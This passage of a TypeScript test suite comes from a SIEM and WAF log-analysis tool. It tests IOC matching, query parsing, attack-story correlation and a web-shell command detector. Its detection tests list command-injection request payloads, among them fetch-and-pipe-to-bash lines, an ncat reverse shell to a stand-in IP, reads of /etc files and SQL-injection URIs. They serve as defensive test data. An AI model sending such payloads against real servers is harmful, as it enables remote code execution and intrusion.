        get(target, prop, receiver): unknown {
          if (typeof prop === 'string' && /^[0-9]+$/.test(prop)) lineAccessed += 1;
          return Reflect.get(target, prop, receiver) as unknown;
        },
      }
    );
    const lineBounded = parseSiemBatch(lazyManyLines, { maxLines: 5 });
    expect(lineBounded.events).toHaveLength(5);
    expect(lineBounded.rejected).toHaveLength(1);
    expect(lineBounded.rejected[0]?.reason).toContain('maximum of 5 events');
    expect(lineAccessed).toBeLessThanOrEqual(7);
  });

  it('normalizes IPv4-mapped IPv6 CIDRs and addresses consistently in SIEM IOC index', () => {
    const iocs: SiemIocEntry[] = [
      {
        ioc_type: 'cidr',
        ioc_value: '::ffff:192.0.2.0/120',
        severity: 'high',
        confidence: 90,
        source: 'northwind-feed',
      },
      {
        ioc_type: 'cidr',
        ioc_value: '::ffff:203.0.113.10/128',
        severity: 'critical',
        confidence: 95,
        source: 'northwind-feed',
      },
    ];
    const index = compileIocIndex(iocs);
    expect(index.cidrV4ByPrefix.get(24)?.size).toBe(1);
    expect(index.cidrV4ByPrefix.get(32)?.size).toBe(1);
    expect(index.cidrV6ByPrefix.size).toBe(0);

    const makeIpEvent = (srcIp: string, seed: string): NormalizedSiemEvent => ({
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action: 'request',
      outcome: 'logged',
      severity: 'info',
      src_ip: srcIp,
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: seed.padStart(64, 'c'),
    });

    const plainHit = matchSiemIocs([makeIpEvent('192.0.2.55', '1')], index);
    expect(plainHit).toHaveLength(1);
    expect(plainHit[0]?.ioc.ioc_value).toBe('::ffff:192.0.2.0/120');

    const mappedHit = matchSiemIocs([makeIpEvent('::ffff:192.0.2.55', '2')], index);
    expect(mappedHit).toHaveLength(1);
    expect(mappedHit[0]?.ioc.ioc_value).toBe('::ffff:192.0.2.0/120');

    const mappedHostHit = matchSiemIocs([makeIpEvent('::ffff:203.0.113.10', '3')], index);
    expect(mappedHostHit).toHaveLength(1);
    expect(mappedHostHit[0]?.ioc.ioc_value).toBe('::ffff:203.0.113.10/128');

    const miss = matchSiemIocs([makeIpEvent('192.0.3.1', '4')], index);
    expect(miss).toEqual([]);
  });

  it('round-trips reserved boolean words and free-text prefix wildcards in parseSiemQuery normalized output', () => {
    const roundTripCases = [
      '-AND',
      '-OR',
      '-NOT',
      '-"AND" AND "OR" AND "NOT"',
      'admin*',
      'NOT admin* AND path:/api/v1/*',
      'AND* AND severity:high',
    ];

    for (const raw of roundTripCases) {
      const first = parseSiemQuery(raw);
      expect(first.errors, raw).toEqual([]);
      const reparsed = parseSiemQuery(first.normalized);
      expect(reparsed.errors, `reparsed(${raw}) => ${first.normalized}`).toEqual([]);
      expect(
        reparsed.clauses.map(({ field, operator, value, negated }) => ({
          field,
          operator,
          value,
          negated,
        })),
        raw
      ).toEqual(
        first.clauses.map(({ field, operator, value, negated }) => ({
          field,
          operator,
          value,
          negated,
        }))
      );
    }

    expect(parseSiemQuery('-AND').normalized).toBe('NOT "AND"');
    expect(parseSiemQuery('-OR').normalized).toBe('NOT "OR"');
    expect(parseSiemQuery('-NOT').normalized).toBe('NOT "NOT"');
    expect(parseSiemQuery('admin* AND path:/api/v1/*').normalized).toBe(
      'admin* AND path:/api/v1/*'
    );
  });

  it('enforces target_scope hostname matching in WAF mitigation effectiveness scoring', () => {
    const deployedAt = '2026-12-26T00:00:00.000Z';
    const now = new Date('2026-12-28T00:00:00.000Z');
    const mitigation = {
      rule_name: 'waf-orders-sqli',
      target_scope: 'api.northwind.example/api/v1/orders',
      rule_mode: 'audit_only' as const,
      deployed_at: deployedAt,
    };

    const lines: string[] = [];
    // Only 5 matching requests on the scoped host (below 20-request traffic floor)
    for (let i = 0; i < 5; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `scoped-${i}`,
          EdgeStartTimestamp: '2026-12-27T10:00:00Z',
          ClientIP: `192.0.2.${i + 1}`,
          ClientRequestHost: 'api.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/orders/${i}`,
          EdgeResponseStatus: 200,
          Action: 'allow',
        })
      );
    }
    // 50 requests on a DIFFERENT host sharing the same path AND even the same rule ID must be ignored
    for (let i = 0; i < 50; i += 1) {
      lines.push(
        JSON.stringify({
          RayID: `other-host-${i}`,
          EdgeStartTimestamp: '2026-12-27T11:00:00Z',
          ClientIP: '198.51.100.77',
          ClientRequestHost: 'other.northwind.example',
          ClientRequestMethod: 'GET',
          ClientRequestURI: `/api/v1/orders?id=${i}%20union%20select%201`,
          EdgeResponseStatus: 403,
          Action: 'block',
          RuleID: 'waf-orders-sqli',
        })
      );
    }

    const report = analyzeWafMitigationTelemetry(mitigation, parseSiemBatch(lines).events, { now });
    expect(report.total_scope_requests).toBe(5);
    expect(report.rule_matched_hits).toBe(0);
    expect(report.attack_hits).toBe(0);
    expect(report.blocked_hits).toBe(0);
    expect(report.promotion_readiness).toBe('insufficient_traffic');
  });

  it('keeps temporally separated runtime clusters as distinct stories when both share one open finding', () => {
    const sharedFinding = {
      id: randomUUID(),
      rule_id: 'panoptes:sqli-orders',
      title: 'SQL injection in orders endpoint',
      severity: 'high' as const,
      status: 'open',
      host: 'api-prod-01.northwind.example',
      route: '/api/v1/orders',
    };

    const batch = parseSiemBatch([
      JSON.stringify({
        RayID: 'cluster-a-1',
        EdgeStartTimestamp: '2026-12-28T08:00:00Z',
        ClientIP: '198.51.100.11',
        ClientRequestHost: 'api-prod-01.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/orders?id=1%20union%20select%201',
        EdgeResponseStatus: 403,
        Action: 'block',
      }),
      JSON.stringify({
        RayID: 'cluster-b-1',
        EdgeStartTimestamp: '2026-12-28T14:00:00Z',
        ClientIP: '203.0.113.22',
        ClientRequestHost: 'api-prod-01.northwind.example',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/orders?id=2%20union%20select%202',
        EdgeResponseStatus: 403,
        Action: 'block',
      }),
    ]);

    const stories = correlateCrossLayerAttackStory({
      siem_events: batch.events,
      open_findings: [sharedFinding],
      window_seconds: 1800,
    });

    expect(stories).toHaveLength(2);
    expect(stories[0]?.story_key).not.toBe(stories[1]?.story_key);
    for (const story of stories) {
      expect(story.layers_involved).toContain('waf_siem');
      expect(story.layers_involved).toContain('static_finding');
      expect(story.timeline.some((entry) => entry.ref_id === sharedFinding.id)).toBe(true);
    }
  });

  it('formats IPv6 /48 network buckets canonically with colon-separated hextets', () => {
    const v6Event: NormalizedSiemEvent = {
      observed_at: '2026-12-28T12:00:00.000Z',
      source_type: 'waf_http',
      source_name: 'edge',
      category: 'http',
      action: 'request',
      outcome: 'success',
      severity: 'info',
      src_ip: '2001:db8:abcd:1234::1',
      tags: [],
      indicators: [],
      mitre_techniques: [],
      attrs: {},
      raw_digest: 'd'.repeat(64),
    };

    const novelIdx = SIEM_BEHAVIORAL_FEATURE_NAMES.indexOf('novel_network_ratio');
    expect(novelIdx).toBeGreaterThanOrEqual(0);

    const matchingBaseline = siemAndEdrToBehavioralWindow({
      subject_kind: 'network',
      subject_id: '2001:db8:abcd:1234::1',
      siem_events: [v6Event],
      baseline: { known_networks: ['2001:db8:abcd::/48'] },
    });
    expect(matchingBaseline.feature_vector[novelIdx]).toBe(0);

    // Malformed unseparated hex string must NOT match canonical /48 bucket
    const legacyMalformed = siemAndEdrToBehavioralWindow({
      subject_kind: 'network',
      subject_id: '2001:db8:abcd:1234::1',
      siem_events: [v6Event],
      baseline: { known_networks: ['20010db8abcd::/48'] },
    });
    expect(legacyMalformed.feature_vector[novelIdx]).toBe(1);
  });
});

describe('HTTP shell_command tagging and siem:web_shell_commands_answered', () => {
  const longBase64Session =
    '/account?session=' + 'YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXowMTIzNDU2Nzg5+/'.repeat(4) + '==';

  const MUST_TAG_SHELL_COMMAND: readonly string[] = [
    '/page?x=echo+aWQK+|+bash',
    '/page?x=cat+a.txt|sh',
    '/page?x=echo%20aWQ%3D%20%7C%20base64%20-d%20%3E%20/tmp/.a%3B%20python3%20/tmp/.a',
    '/page?x=curl%20-s%20https://example.net/a%20%7C%20sudo%20bash',
    '/page?x=cd%20/tmp%20%26%26%20curl%20-k%20https://example.net/x%20-o%20y',
    '/page?x=ls%20-la%20/tmp%3B%20cat%20/etc/hosts',
    "/page?x=bash%20-c%20'id'",
    '/page?x=id%3Buname%20-a',
    '/page?x=1;id%0d%0a',
    '/page?x=echo+aWQK|bash%0d%0a',
    '/page?x=1%0d%0awhoami%0d%0a',
    '/page?x=1;curl+evil.example.net/p.sh',
    '/page?x=1;wget+203.0.113.50/a',
    '/page?x=1;nc+203.0.113.50+4444',
    '/page?x=1;chmod+777+a.sh',
    '/page?x=1;python3+exploit.py',
    '/page?x=1;ncat+-e+/bin/bash+203.0.113.50+4444',
    '/page?x=1;/bin/cat+/etc/hosts',
    '/page?x=bash%20-c%20id',
    '/api?a=it`s&b=`id`',
    '/api?ip=192.0.2.1;id&port=80',
    '/api/ping?host=localhost&&id',
    '/api/ping?host=localhost%7C%7Cid',
    '/page?x=1;/usr/local/bin/id',
    '/page?x=1;ncat+203.0.113.50+4444',
    '/page?x=1;chmod+u+x+shell.sh',
    '/page?x=1;chmod%20u%2Bx%20shell.sh',
    '/page?x=1;python3+sub/exploit.py',
    '/page?x=curl%20-s%20https://example.net/a%202%3E%261%20%7C%20sh',
    '/page?x=echo%20aWQK%20%7C%20base64%20-d%20%7C%20bash',
    '/api/run?q=echo%2520aWQK%2520%257C%2520base64%2520--decode%2520%257C%2520SH',
    '/search?q=curl+-fsSL+https://example.com/init.sh+|+sh',
    '/api/fetch?u=wget%20-qO-%20http://example.net/p%20%7C%20dash',
    '/upload?x=echo+YWJj+|+base64+--decode+|+tee+/tmp/out',
    '/api/v1/export;whoami',
    '/cgi-bin/%2Fbin%2Fsh%20-c%20id',
    '/api/check?host=$(uname%20-a)',
    '/api/check?host=%60id%60',
    '/api/exec?p=/bin/sh+-c+whoami',
    '/api/ping?host=192.0.2.1;%20id',
    '/api/ping?host=192.0.2.1%20%26%26%20uname%20-a',
    '/api/run?x=1;python3+-c+import+os',
    '/api/run?x=1%7Cperl%20-e%20system',
    '/api/run?x=1%26%26php%20-r%201',
    '/api/run?x=1%0Azsh',
  ];

  const MUST_NOT_TAG_SHELL_COMMAND: readonly string[] = [
    '/search?q=how+to+use+bash',
    '/items?tags=a|shirts',
    '/search?q=curly+hair;+ideas',
    '/docs/base64-decode',
    '/download?file=install.sh',
    '/blog/python-vs-perl',
    '/go?redirect=/shop/bash-guide',
    '/items?ids=1;2;3',
    '/search?q=id;name',
    '/search?q=R%26D+%26%26+sales',
    '/cart?price=$(20)',
    longBase64Session,
    '/search?a=%zz&b=%&c=%c0%af',
    '/search?x=%25c0%25af&y=%2%20ok&z=%',
    '/search?q=base64+-d+flag+reference',
    '/search?q=base64+--decode+examples',
    '/docs?q=curl+and+wget+comparison',
    '/items?tags=foo|bashful',
    '/items?tags=foo|pythonic',
    '/items?filter=a;id=42',
    '/items?filter=a;id_number',
    '/items?filter=a;bash-completion',
    '/items?tpl=$(price)+$(total)',
    '/docs?q=`hello+world`',
    '/docs?q=`foo`+id+`bar`',
    '/items?fields=name|id&sort=asc',
    '/search?q=cats;+cat+food',
    '/docs/usr/bin/sh',
    '/api/v1/items?a=1&id=99&sh=true&bash=yes',
    '/items?images=node:22|php:8.3',
    '/items?q=a;bash/guide',
    '/items?q=$(id/foo)',
    '/items?tags=foo|sh',
    '/jobs?skills=java|python|perl',
    '/jobs?langs=php;python;go',
    '/jobs?shells=bash;zsh;sh',
    '/search?q=python;+perl;+php+jobs',
    '/search?q=sh+|+bash+comparison',
    '/search?q=curl+|+bash+is+a+bad+idea',
    '/search?q=men;+id+cards',
    '/search?q=host+name;+hostname+lookup',
    '/theme?css=a{b:c};id{d:e}',
    '/docs?q=curl+-k+option',
    '/items?fields=name;id&sort=asc',
    '/api/export?columns=name;email;id',
    '/api/servers?fields=ip;hostname;region',
    '/items?filter=a;id-number',
    '/items?filter=a;hostname-prod',
    '/items?filter=a;pwd-reset',
    '/items?filter=a;uname-sort',
    '/search?q=cat+food|bash-completion',
    '/jobs?q=prev+role&skills=java|sh',
    '/items?q=attr+value&lang=en|sh',
    '/items?q=my+cat+photo&tags=a|bash',
    '/search?q=echo+dot&tags=a|sh',
    '/api?a=it`s&b=id&c=`x`',
    '/items?fields=field1;id&p=1',
    '/api/export?cols=col2;hostname;col3',
    '/go?next=/search?q=cat%20food%26tags=a|sh',
    '/search?q=cat+food;tags=a|sh',
    '/search?q=echo+chamber;lang=en|bash',
  ];

  function makeNginxJsonLine(
    uri: string,
    opts: {
      observedAt?: string;
      srcIp?: string;
      host?: string;
      status?: number;
      wafAction?: string;
    } = {}
  ): string {
    return JSON.stringify({
      time_iso8601: opts.observedAt ?? '2026-12-28T12:00:00Z',
      remote_addr: opts.srcIp ?? '198.51.100.42',
      host: opts.host ?? 'app.northwind.example',
      request_method: 'GET',
      request_uri: uri,
      status: opts.status ?? 200,
      ...(opts.wafAction ? { waf_action: opts.wafAction } : {}),
    });
  }

  it('tags every shell command request with shell_command, rce, and attack', () => {
    expect(MUST_TAG_SHELL_COMMAND.length).toBeGreaterThanOrEqual(12);
    for (const uri of MUST_TAG_SHELL_COMMAND) {
      const parsed = parseSiemLine(makeNginxJsonLine(uri));
      expect(parsed.ok, uri).toBe(true);
      if (!parsed.ok) continue;
      expect(parsed.event.tags, uri).toContain('shell_command');
      expect(parsed.event.tags, uri).toContain('rce');
      expect(parsed.event.tags, uri).toContain('attack');
    }
  });

  it('does not tag harmless requests or malformed escapes as shell_command', () => {
    expect(MUST_NOT_TAG_SHELL_COMMAND.length).toBeGreaterThanOrEqual(20);
    for (const uri of MUST_NOT_TAG_SHELL_COMMAND) {
      const parsed = parseSiemLine(makeNginxJsonLine(uri));
      expect(parsed.ok, uri).toBe(true);
      if (!parsed.ok) continue;
      expect(parsed.event.tags, uri).not.toContain('shell_command');
      if (uri === longBase64Session) {
        expect(parsed.event.http_path).toContain('YWJjZGVm');
      }
      if (uri === '/items?tags=a|shirts') {
        expect(parsed.event.tags).not.toContain('rce');
        expect(parsed.event.tags).not.toContain('attack');
      }
    }
  });

  it('respects the 1024-character path limit without tagging trailing content past the bound', () => {
    const beyondBound = '/page?pad=' + 'a'.repeat(1030) + ';id';
    const parsed = parseSiemLine(makeNginxJsonLine(beyondBound));
    expect(parsed.ok).toBe(true);
    if (parsed.ok) {
      expect(parsed.event.tags).not.toContain('shell_command');
    }
  });

  it('classifies 1024-character adversarial repetitions in linear time well under 50 ms', () => {
    for (const unit of ['|', ';', '`', '$(', 'base64 ']) {
      const payload = '/' + unit.repeat(Math.ceil(1024 / unit.length)).slice(0, 1023);
      const line = makeNginxJsonLine(payload);
      const start = performance.now();
      const parsed = parseSiemLine(line);
      const elapsedMs = performance.now() - start;
      expect(parsed.ok, unit).toBe(true);
      expect(elapsedMs, unit).toBeLessThan(50);
    }
  });

  it('fires siem:web_shell_commands_answered once for 3 answered commands and stays quiet otherwise', () => {
    const compiled = BUILTIN_SIEM_RULES.map(compileSiemRule);
    const rule = BUILTIN_SIEM_RULES.find((r) => r.rule_key === 'siem:web_shell_commands_answered');
    expect(rule).toBeDefined();
    expect(rule?.severity).toBe('high');
    expect(rule?.mitre_techniques).toEqual(['T1505.003', 'T1059.004']);

    const commands = [
      '/page?x=echo%20aWQK%20%7C%20base64%20-d%20%7C%20bash',
      '/api/ping?host=192.0.2.1;%20id',
      '/api/check?host=$(uname%20-a)',
    ];

    const run = (lines: readonly string[]) =>
      evaluateSiemRules(parseSiemBatch(lines).events, compiled).filter(
        (m) => m.rule_key === 'siem:web_shell_commands_answered'
      );

    const answeredThree = run(
      commands.map((uri, i) =>
        makeNginxJsonLine(uri, {
          observedAt: `2026-12-28T12:0${i}:00Z`,
          status: 200 + i,
        })
      )
    );
    expect(answeredThree).toHaveLength(1);
    expect(answeredThree[0]?.severity).toBe('high');
    expect(answeredThree[0]?.mitre_techniques).toEqual(['T1505.003', 'T1059.004']);
    expect(answeredThree[0]?.event_count).toBe(3);

    const answeredTwo = run(
      commands.slice(0, 2).map((uri, i) =>
        makeNginxJsonLine(uri, {
          observedAt: `2026-12-28T12:0${i}:00Z`,
          status: 200,
        })
      )
    );
    expect(answeredTwo).toHaveLength(0);

    const scanner403 = run(
      commands.map((uri, i) =>
        makeNginxJsonLine(uri, {
          observedAt: `2026-12-28T12:0${i}:00Z`,
          status: i === 2 ? 404 : 403,
        })
      )
    );
    expect(scanner403).toHaveLength(0);

    const blockedThree = run(
      commands.map((uri, i) =>
        makeNginxJsonLine(uri, {
          observedAt: `2026-12-28T12:0${i}:00Z`,
          status: 200,
          wafAction: 'block',
        })
      )
    );
    expect(blockedThree).toHaveLength(0);

    const twoSources = run(
      commands.map((uri, i) =>
        makeNginxJsonLine(uri, {
          observedAt: `2026-12-28T12:0${i}:00Z`,
          srcIp: i < 2 ? '198.51.100.42' : '203.0.113.19',
          status: 200,
        })
      )
    );
    expect(twoSources).toHaveLength(0);

    const plainAccessLog = run(
      commands.map(
        (uri, i) =>
          `198.51.100.42 - - [28/Dec/2026:12:0${i}:00 +0000] "GET ${uri} HTTP/1.1" 200 512 "-" "-"`
      )
    );
    expect(plainAccessLog).toHaveLength(1);

    const outsideWindow = run([
      makeNginxJsonLine(commands[0]!, { observedAt: '2026-12-28T12:00:00Z', status: 200 }),
      makeNginxJsonLine(commands[1]!, { observedAt: '2026-12-28T12:05:01Z', status: 200 }),
      makeNginxJsonLine(commands[2]!, { observedAt: '2026-12-28T12:10:02Z', status: 200 }),
    ]);
    expect(outsideWindow).toHaveLength(0);
  });
});
